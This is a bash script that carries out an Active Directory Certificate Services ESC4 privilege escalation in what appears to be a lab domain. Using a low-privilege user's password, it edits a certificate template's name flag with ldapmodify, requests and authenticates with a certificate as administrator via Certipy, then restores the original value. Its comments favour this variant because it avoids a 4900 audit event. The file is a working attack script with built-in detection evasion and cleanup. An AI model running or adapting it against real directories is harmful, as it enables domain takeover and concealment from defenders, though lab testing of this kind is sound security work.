#!/usr/bin/env bash
# esc4-minimal-edit.sh - ESC4 with the smallest possible directory change.
#
# A single WriteProperty on msPKI-Certificate-Name-Flag, done with ldapmodify as
# alice, instead of Certipy's ESC1 default configuration (which rewrites six
# attributes plus nTSecurityDescriptor). This is the variant a WriteProperty-only
# ACE allows, and the variant that produces no 4900.
#
# Then: request as administrator, authenticate, and put the original value back.
set -u
export PATH=$HOME/.local/bin:$PATH
W=/tmp/esc4
mkdir -p "$W"; cd "$W" || exit 1

DC=10.0.0.10
CA=10.0.0.11
BASE="CN=ESC4-Writable,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local"
LDAP="ldap://$DC:389"
BIND=(-D "alice@lab.local" -w 'P@ssw0rd-alice' -x)
ORIG=-1509949440      # 0xA6000000, the value before the block
SID=S-1-5-21-1111111111-2222222222-3333333333-500

ts() { date '+%H:%M:%S'; }
say() { printf '\n[%s] ==== %s ====\n' "$(ts)" "$*"; }

say "1. current name flag before the edit"
ldapsearch -H "$LDAP" "${BIND[@]}" -b "$BASE" msPKI-Certificate-Name-Flag 2>&1 | grep -E '^msPKI-Certificate-Name-Flag|^dn:'

say "2. single-attribute modify to 1 (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)"
T0=$(date +%s)
printf 'dn: %s\nchangetype: modify\nreplace: msPKI-Certificate-Name-Flag\nmsPKI-Certificate-Name-Flag: 1\n' "$BASE" \
  | ldapmodify -H "$LDAP" "${BIND[@]}" 2>&1
echo "edit end: $(ts)"

say "3. read back"
ldapsearch -H "$LDAP" "${BIND[@]}" -b "$BASE" msPKI-Certificate-Name-Flag 2>&1 | grep -E '^msPKI-Certificate-Name-Flag|^dn:'

say "4. request as administrator with a supplied SID, retry every 10 s"
ATTEMPT=0; ISSUED=0
while [ $ATTEMPT -lt 12 ]; do
    ATTEMPT=$((ATTEMPT+1))
    rm -f minimal-admin.pfx
    OUT=$(certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $DC -ns $DC -target $CA \
            -ca LAB-CA01-CA -template ESC4-Writable -upn administrator@lab.local -sid "$SID" \
            -out minimal-admin.pfx 2>&1)
    echo "--- attempt $ATTEMPT at $(ts) ---"
    printf '%s\n' "$OUT"
    if printf '%s' "$OUT" | grep -q "Wrote certificate and private key"; then
        ISSUED=1
        echo "RELOAD_RESULT: issued on attempt $ATTEMPT, $(( $(date +%s) - T0 )) seconds after the edit"
        break
    fi
    sleep 10
done
[ $ISSUED -eq 0 ] && echo "RELOAD_RESULT: never issued"

say "5. authenticate"
certipy auth -pfx minimal-admin.pfx -dc-ip $DC -ns $DC 2>&1

say "6. put the original value back"
printf 'dn: %s\nchangetype: modify\nreplace: msPKI-Certificate-Name-Flag\nmsPKI-Certificate-Name-Flag: %s\n' "$BASE" "$ORIG" \
  | ldapmodify -H "$LDAP" "${BIND[@]}" 2>&1
ldapsearch -H "$LDAP" "${BIND[@]}" -b "$BASE" msPKI-Certificate-Name-Flag 2>&1 | grep -E '^msPKI-Certificate-Name-Flag'

say "done"
